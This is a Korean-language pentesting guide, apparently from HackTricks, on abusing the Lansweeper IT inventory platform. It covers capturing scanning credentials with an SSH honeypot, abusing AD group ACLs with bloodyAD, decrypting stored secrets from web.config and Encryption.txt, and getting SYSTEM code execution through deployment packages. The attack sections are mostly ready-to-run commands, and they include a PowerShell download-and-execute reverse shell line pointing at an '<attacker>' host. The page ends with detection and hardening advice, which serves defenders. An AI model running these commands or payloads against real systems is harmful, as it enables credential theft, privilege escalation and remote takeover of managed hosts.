# <span class="translation-source-anchor" id="lansweeper-abuse-credential-harvesting-secrets-decryption-and-deployment-rce"></span>Lansweeper 악용: 자격 증명 수집, 비밀 정보 복호화 및 배포 기능을 통한 RCE

{{#include ../../banners/hacktricks-training.md}}

Lansweeper는 Windows에 흔히 배포되고 Active Directory와 통합되는 IT 자산 검색 및 인벤토리 플랫폼입니다. Lansweeper에 구성된 자격 증명은 검색 엔진이 SSH, SMB/WMI, WinRM과 같은 프로토콜을 통해 자산에 인증하는 데 사용됩니다. 잘못된 구성으로 인해 다음과 같은 문제가 자주 발생합니다.

- 검색 대상을 공격자가 제어하는 호스트(허니팟)로 리디렉션해 자격 증명을 가로챔
- Lansweeper 관련 그룹에 노출된 AD ACL을 악용해 원격 액세스 권한 획득
- 호스트에서 Lansweeper에 구성된 비밀 정보(연결 문자열 및 저장된 검색 자격 증명) 복호화
- 배포 기능을 통해 관리 대상 엔드포인트에서 코드 실행(대개 SYSTEM 권한으로 실행)

이 페이지에서는 침투 테스트 중 이러한 동작을 악용하는 실용적인 공격자 워크플로와 명령을 요약합니다.

## <span class="translation-source-anchor" id="1-harvest-scanning-credentials-via-honeypot-ssh-example"></span>1) 허니팟을 통한 검색 자격 증명 수집(SSH 예시)

개요: 사용자의 호스트를 가리키는 검색 대상을 만들고 기존 검색 자격 증명을 해당 대상에 연결합니다. 검색이 실행되면 Lansweeper가 해당 자격 증명으로 인증을 시도하고, 허니팟에서 이를 캡처할 수 있습니다.<sup>[[1]](#references)</sup>

단계 개요(웹 UI):
- 검색 → 검색 대상 → 검색 대상 추가
  - 유형: IP 범위(또는 단일 IP) = 사용자의 VPN IP
  - SSH 포트를 연결 가능한 값으로 구성(예: 22번 포트가 차단된 경우 2022)
  - 일정을 비활성화하고 수동으로 실행할 계획을 세웁니다.
- 검색 → 검색 자격 증명 → Linux/SSH 자격 증명이 있는지 확인하고 새 대상에 연결합니다(필요에 따라 모두 활성화).
- 대상에서 “지금 검색”을 클릭합니다.
- SSH 허니팟을 실행하고 시도된 사용자 이름/암호를 가져옵니다.

sshesame 사용 예:<sup>[[2]](#references)</sup>

```yaml
# sshesame.yaml
server:
  listen_address: 0.0.0.0:2022
```

```bash
# Prefer a current release/container; the package in Debian-derived repositories may be stale
sshesame -config sshesame.yaml

# Or run the maintained container image
docker run --rm -it -p 2022:2022 \
  -v "$PWD/sshesame.yaml:/config.yaml:ro" ghcr.io/jaksi/sshesame
# Expect client banner similar to RebexSSH and cleartext creds
# authentication for user "svc_inventory_lnx" with password "<password>" accepted
# connection with client version "SSH-2.0-RebexSSH_5.0.x" established
```

캡처한 자격 증명이 DC 서비스에서 유효한지 확인합니다.

```bash
# SMB/LDAP/WinRM checks (NetExec)
netexec smb   inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
netexec ldap  inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
netexec winrm inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
```

참고
- 다른 프로토콜은 같은 방식으로 동작하지 않습니다. SMB/WinRM 리스너는 일반적으로 평문 암호가 아니라 NTLM 챌린지-응답을 획득합니다. 이를 크래킹하거나 릴레이할 수 있는지는 협상된 프로토콜 보호 기능에 따라 달라집니다. [네트워크 포이즈닝 및 릴레이 공격](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md)을 참조하세요. SSH 암호 인증은 대개 평문을 얻을 수 있는 가장 간단한 경우입니다.
- SSH 공개 키 인증을 사용하면 서버에 사용자 이름과 공개 키 지문이 노출되지만, **개인 키**나 해당 키의 암호 구문은 노출되지 않습니다. 허니팟에서 이를 알아낼 수 있다고 기대하는 대신, 침해된 Lansweeper 서버에서 키 기반 자격 증명을 복구하세요.<sup>[[2]](#references)</sup>
- 많은 스캐너는 RebexSSH와 같은 고유한 클라이언트 배너로 자신을 식별하고, 무해한 명령(uname, whoami 등)을 실행하려고 합니다.

### <span class="translation-source-anchor" id="credential-selection-order-matters"></span>자격 증명 선택 순서가 중요합니다

다시 검색할 때 Lansweeper는 먼저 해당 자산에서 마지막으로 성공한 자격 증명을 다시 시도하고, 그다음 명시적으로 매핑된 자격 증명을 설정된 순서대로 시도한 뒤, 마지막으로 같은 유형의 전역 자격 증명을 시도합니다. 따라서 첫 번째 비밀번호 인증을 받아들이는 허니팟은 일반적으로 이후 대체 자격 증명을 관찰하지 못합니다. 승인된 자격 증명 경로 평가 중에 전체 대체 순서를 확인하는 것이 목적이라면 시도를 기록하고 거부하세요.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="2-ad-acl-abuse-gain-remote-access-by-adding-yourself-to-an-app-admin-group"></span>2) AD ACL 악용: 앱 관리자 그룹에 자신을 추가해 원격 액세스 확보

BloodHound를 사용해 침해된 계정의 유효 권한을 열거합니다. 흔히 발견되는 사례는 스캐너 또는 앱 전용 그룹(예: “Lansweeper Discovery”)에 권한 있는 그룹(예: “Lansweeper Admins”)에 대한 GenericAll 권한이 있는 경우입니다. 권한 있는 그룹이 “Remote Management Users”의 구성원이기도 하다면, 자신을 추가하는 즉시 WinRM을 사용할 수 있습니다.<sup>[[1]](#references)[[5]](#references)</sup>

수집 예시:

```bash
# NetExec collection with LDAP
netexec ldap inventory.sweep.vl -u svc_inventory_lnx -p '<password>' --bloodhound -c All --dns-server <DC_IP>

# RustHound-CE collection (zip for BH CE import)
rusthound-ce --domain sweep.vl -u svc_inventory_lnx -p '<password>' -c All --zip
```

BloodyAD(Linux)로 그룹의 GenericAll 권한 악용:<sup>[[4]](#references)</sup>

```bash
# Add our user into the target group
bloodyAD --host inventory.sweep.vl -d sweep.vl -u svc_inventory_lnx -p '<password>' \
  add groupMember "Lansweeper Admins" svc_inventory_lnx

# Confirm WinRM access if the group grants it
netexec winrm inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
```

그런 다음 대화형 셸을 가져옵니다:

```bash
evil-winrm -i inventory.sweep.vl -u svc_inventory_lnx -p '<password>'
```

팁: Kerberos 작업은 시간에 민감합니다. KRB_AP_ERR_SKEW가 발생하면 먼저 DC와 시간을 동기화하세요:

```bash
sudo ntpdate <dc-fqdn-or-ip>   # or rdate -n <dc-ip>
```

## <span class="translation-source-anchor" id="3-decrypt-lansweeper-configured-secrets-on-the-host"></span>3) 호스트에서 Lansweeper에 설정된 비밀 값 복호화

Lansweeper 서버에서 ASP.NET 사이트는 일반적으로 암호화된 연결 문자열과 애플리케이션에서 사용하는 대칭 키를 저장합니다. 적절한 로컬 액세스 권한이 있으면 DB 연결 문자열을 복호화한 다음 저장된 스캔 자격 증명을 추출할 수 있습니다.<sup>[[1]](#references)</sup>

일반적인 위치:
- 웹 구성: `C:\Program Files (x86)\Lansweeper\Website\web.config`
  - `<connectionStrings configProtectionProvider="DataProtectionConfigurationProvider">` … `<EncryptedData>…`
- 애플리케이션 키: `C:\Program Files (x86)\Lansweeper\Key\Encryption.txt`

SharpLansweeperDecrypt를 사용하면 저장된 자격 증명의 복호화와 덤프를 자동화할 수 있습니다. 인수를 지정하지 않으면 현재 실행 파일이 `web.config`를 복호화하고 데이터베이스에 연결한 다음 설정된 모든 스캔 자격 증명을 덤프합니다. 암호화된 값과 키 파일이 이미 있는 경우 `-e`를 사용해 오프라인 또는 수동으로 복호화할 수도 있습니다:<sup>[[3]](#references)</sup>

```powershell
# Automatic: use the default web.config and Encryption.txt locations
.\SharpLansweeperDecrypt.exe

# Manual: decrypt one database value with an explicit key file
.\SharpLansweeperDecrypt.exe -e '<encrypted-base64-value>' `
  -p 'C:\Program Files (x86)\Lansweeper\Key\Encryption.txt'

# The repository also provides LansweeperDecrypt.ps1 when loading .NET tooling is unsuitable
powershell -ExecutionPolicy Bypass -File .\LansweeperDecrypt.ps1
```

예상 출력에는 DB 연결 정보와 전체 환경에서 사용되는 Windows 및 Linux 계정 등의 평문 스캔 자격 증명이 포함됩니다. 이러한 계정은 도메인 호스트에서 로컬 권한이 높은 경우가 많습니다:

```text
Inventory Windows  SWEEP\svc_inventory_win  <StrongPassword!>
Inventory Linux    svc_inventory_lnx        <StrongPassword!>
```

복구한 Windows 스캔 자격 증명을 사용해 권한 있는 액세스를 확보합니다:

```bash
netexec winrm inventory.sweep.vl -u svc_inventory_win -p '<StrongPassword!>'
# Typically local admin on the Lansweeper-managed host; often Administrators on DCs/servers
```

## <span class="translation-source-anchor" id="4-lansweeper-deployment--system-rce"></span>4) Lansweeper 배포 → SYSTEM 원격 코드 실행

“Lansweeper Admins”의 구성원은 웹 UI에서 배포 및 구성을 볼 수 있습니다. Deployment → Deployment packages에서 대상 자산에 임의 명령을 실행하는 패키지를 만들 수 있습니다. Lansweeper는 관리용 스캔 자격 증명을 사용해 대상의 Task Scheduler와 `C$`에 접근한 다음, 배포 작업을 만듭니다. 패키지에서 **System Account** 실행 모드를 사용하면 페이로드는 `NT AUTHORITY\SYSTEM`으로 실행됩니다. 다른 실행 모드에서는 매핑된 스캔 자격 증명이나 현재 로그인한 사용자를 사용할 수 있으므로, SYSTEM으로 실행된다고 가정하지 말고 선택한 모드를 확인하세요.<sup>[[1]](#references)[[7]](#references)</sup>

개략적인 단계:
- PowerShell 또는 cmd 한 줄 명령(reverse shell, 사용자 추가 등)을 실행하는 새 Deployment 패키지를 만듭니다.
- 원하는 자산(예: Lansweeper가 실행되는 DC/호스트)을 대상으로 지정하고 Deploy/Run now를 클릭합니다.
- SYSTEM 권한으로 셸을 받습니다.

페이로드 예시(PowerShell):

```powershell
# Simple test
powershell -nop -w hidden -c "whoami > C:\Windows\Temp\ls_whoami.txt"

# Reverse shell example (adapt to your listener)
powershell -nop -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('http://<attacker>/rs.ps1')"
```

작전 보안(OPSEC)
- 배포 작업은 흔적이 많이 남으며 Lansweeper 로그와 Windows 이벤트 로그에 기록됩니다. 신중하게 사용하세요.

### <span class="translation-source-anchor" id="deployment-artifacts-and-a-second-credential-exposure-point"></span>배포 아티팩트와 두 번째 자격 증명 노출 지점

스캐너는 `C$`를 통해 `C:\Windows\LSDeployment`에 배포 실행 파일을 씁니다. 패키지 파일은 일반적으로 `C:\Program Files (x86)\Lansweeper\PackageShare`를 기반으로 하는 `DefaultPackageShare$` 또는 IP 범위별 패키지 공유에서 읽습니다. 중요한 점은 Lansweeper 문서에 따르면 패키지 공유 자격 증명이 배포를 받는 모든 컴퓨터의 레지스트리에 **복호화 가능한 형태로 저장된다**는 것입니다. 침해된 관리 대상 엔드포인트를 해당 공유 계정이 노출될 수 있는 지점으로 간주하고, Lansweeper 활동을 재구성할 때 배포 디렉터리, 예약된 작업 기록 및 구성된 패키지 공유를 조사하세요.<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="detection-and-hardening"></span>탐지 및 보안 강화

- 익명 SMB 열거를 제한하거나 제거하세요. RID 순환과 Lansweeper 공유에 대한 비정상적인 접근을 모니터링하세요.
- 송신 트래픽 제어: 스캐너 호스트에서 나가는 SSH/SMB/WinRM을 차단하거나 엄격히 제한하세요. 비표준 포트(예: 2022)와 Rebex와 같은 비정상적인 클라이언트 배너에 경고를 설정하세요.
- `Website\\web.config` 및 `Key\\Encryption.txt`를 보호하세요. 비밀 정보를 볼트로 옮기고 노출 시 교체하세요. 권한을 최소화한 서비스 계정과 가능한 경우 gMSA 사용을 고려하세요.
- AD 모니터링: Lansweeper 관련 그룹(예: “Lansweeper Admins”, “Remote Management Users”)의 변경 사항과 권한이 있는 그룹에 대한 GenericAll/Write 멤버십을 부여하는 ACL 변경 사항을 경고하세요.
- Deployment 패키지 생성/변경/실행을 감사하고, 새로운 원격 예약 작업을 `C:\Windows\LSDeployment`에 대한 쓰기와 연관 지어 확인하세요. `cmd.exe`/`powershell.exe`를 실행하거나 예상치 못한 아웃바운드 연결을 만드는 패키지에 경고를 설정하세요.
- 패키지 공유 자격 증명에는 **읽기 및 실행** 권한만 부여하고 관리 작업에 재사용하지 마세요. 실용적인 경우 에이전트 기반 인벤토리를 우선 사용하세요. 모든 컴퓨터를 에이전트로 스캔하고 배포 모듈을 사용하지 않는다면 Lansweeper에 저장된 컴퓨터 스캔 자격 증명이 필요하지 않습니다.<sup>[[6]](#references)[[7]](#references)</sup>

## <span class="translation-source-anchor" id="related-topics"></span>관련 주제
- [SMB/LSA/SAMR 열거 및 RID 순환](../../network-services-pentesting/pentesting-smb/rpcclient-enumeration.md)
- [Kerberos 인증 및 시간 오차 고려 사항](kerberos-authentication.md)
- [BloodHound 경로 분석](bloodhound.md)
- [WinRM 사용 및 측면 이동](../lateral-movement/winrm.md)



## <span class="translation-source-anchor" id="references"></span>참고 자료
- [1] [HTB: Sweep — Lansweeper 스캔, AD ACL 및 비밀 정보를 악용해 DC 장악하기(0xdf)](https://0xdf.gitlab.io/2025/08/14/htb-sweep.html)
- [2] [sshesame(SSH 허니팟)](https://github.com/jaksi/sshesame)
- [3] [SharpLansweeperDecrypt](https://github.com/Yeeb1/SharpLansweeperDecrypt)
- [4] [BloodyAD](https://github.com/CravateRouge/bloodyAD)
- [5] [BloodHound CE](https://github.com/SpecterOps/BloodHound)
- [6] [스캔 자격 증명 생성 및 매핑 — Lansweeper Classic](https://docs.lansweeper.com/classic/docs/create-and-map-scanning-credentials)
- [7] [배포 요구 사항 — Lansweeper Classic](https://docs.lansweeper.com/classic/docs/deployment-requirements)
{{#include ../../banners/hacktricks-training.md}}
